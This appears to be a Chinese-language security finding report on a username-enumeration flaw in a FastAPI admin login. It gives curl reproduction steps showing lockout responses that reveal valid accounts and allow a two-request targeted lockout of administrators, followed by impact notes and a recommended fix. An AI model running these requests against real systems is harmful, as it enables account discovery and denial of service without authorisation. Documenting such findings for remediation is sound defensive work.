# shopify-admin :8610 /api/auth/login 锁定计数型用户名枚举 oracle

## 0. 一句话
FastAPI/uvicorn 的 `shopify-admin` 后台登录接口对「账号是否存在」给出稳定可分的锁定行为：真实用户 `admin` 第 2 次错口令即 `423` 并回显精确解锁时间；不存在的用户名连打 8 次始终 `401`，永不进入锁定分支。零凭据即可枚举有效用户名，并可对已知账号做 2 发锁定的定向 DoS。锁定按账号计，`X-Forwarded-For` / `X-Real-IP` 轮换无效（这是正确防护，不要再花时间绕）。

## 1. 前置条件
- `http://<host>:8610`（HTTP 明文高位端口，uvicorn/FastAPI，`shopify-admin v0.2.0`；可先看 `/openapi.json` 确认 `/api/auth/login` 存在）。
- 零 Cookie / 零 Authorization。
- `curl -sS --noproxy '*'` 直连；串行 ≥1.2s；不要拿真实用户做锁定测试，只用 `admin` 与随机不存在名。

## 2. 复现步骤

### 步骤 0：确认接口与 DTO
```bash
T='http://<host>:8610'
curl -sS --noproxy '*' "$T/openapi.json" | python3 -c "import sys,json;d=json.load(sys.stdin);print([p for p in d['paths'] if 'auth' in p])"
```

### 步骤 1：真实用户第 1 发（错口令）
```bash
curl -sS --noproxy '*' -X POST "$T/api/auth/login" -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"zz_wrong_9f3a"}' \
  -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 `401` / 46B / `{"detail":"username or password is incorrect"}`。

### 步骤 2：真实用户第 2 发（进入锁定）
同一 username 再发一次同样错口令。期望 `423` / 66B / `{"detail":"account locked until 2026-11-11T17:38:11.505307+00:00"}` → 账号存在且已锁定，并泄露精确解锁时刻。

### 步骤 3：不存在用户对照（8 发）
```bash
for i in $(seq 1 8); do
  curl -sS --noproxy '*' -X POST "$T/api/auth/login" -H 'Content-Type: application/json' \
    --data-binary '{"username":"zz_no_such_user_9f3a","password":"zz_wrong_9f3a"}' \
    -w ' [%{http_code} %{size_download}B]\n'
  sleep 1.2
done
```
期望 8/8 `401` / 46B，无 423、无计数变化。

### 步骤 4（可选）：确认锁定键是账号而非 IP
在已锁定的 admin 上轮换 `X-Forwarded-For: 1.2.3.4 / 8.8.8.8 / 203.0.113.77`、`X-Real-IP` 再发 → 仍 423，且解锁时间戳逐字节不变 → 锁定按账号计，转发头绕过无效，停止该方向。

## 3. 判据
- 同一 username：第 1 发 401/46B → 第 2 发 423/66B（带 `account locked until`）；
- 不存在 username：连续 8 发恒 401/46B，永不 423；
- 两分支状态码与长度均稳定可分。
满足以上即「锁定计数型用户名 oracle」成立。

## 4. 影响
- 零凭据枚举后台有效用户名（先 `admin`，再按常见运维名扩展）；锁定文案还泄露服务端时钟与精确解锁时间。
- 每个有效账号只需 2 发错口令即可锁到指定时刻 → 可对管理员账号做低成本定向锁定（DoS，需评估业务影响）。

## 5. 常见失败原因
- 所有用户名都 423：可能是按 IP 的全局限速，不是账号锁定；换出口重测，或先用不存在用户做阴性对照。
- 所有用户名都 401 无差分：锁定阈值被调高或已改为统一延迟；继续加发只会污染结论，转做时延差分。
- 第 2 发仍 401：上一发可能因空密码/JSON 不合法被 422 拦截，检查 Content-Type 与 body。
- 423 但无时间戳：返回体被裁剪，仍可按状态码判定，但证据强度下降。
- 走代理后 423→401：平台代理改写或出口不一致；`--noproxy '*'` 直连复测。

## 6. 修复建议
统一失败响应（401 + 同一文案 + 同一长度），锁定状态不要泄露精确解锁时间；对不存在用户也执行等价的假锁定/延迟，消除可观测差异。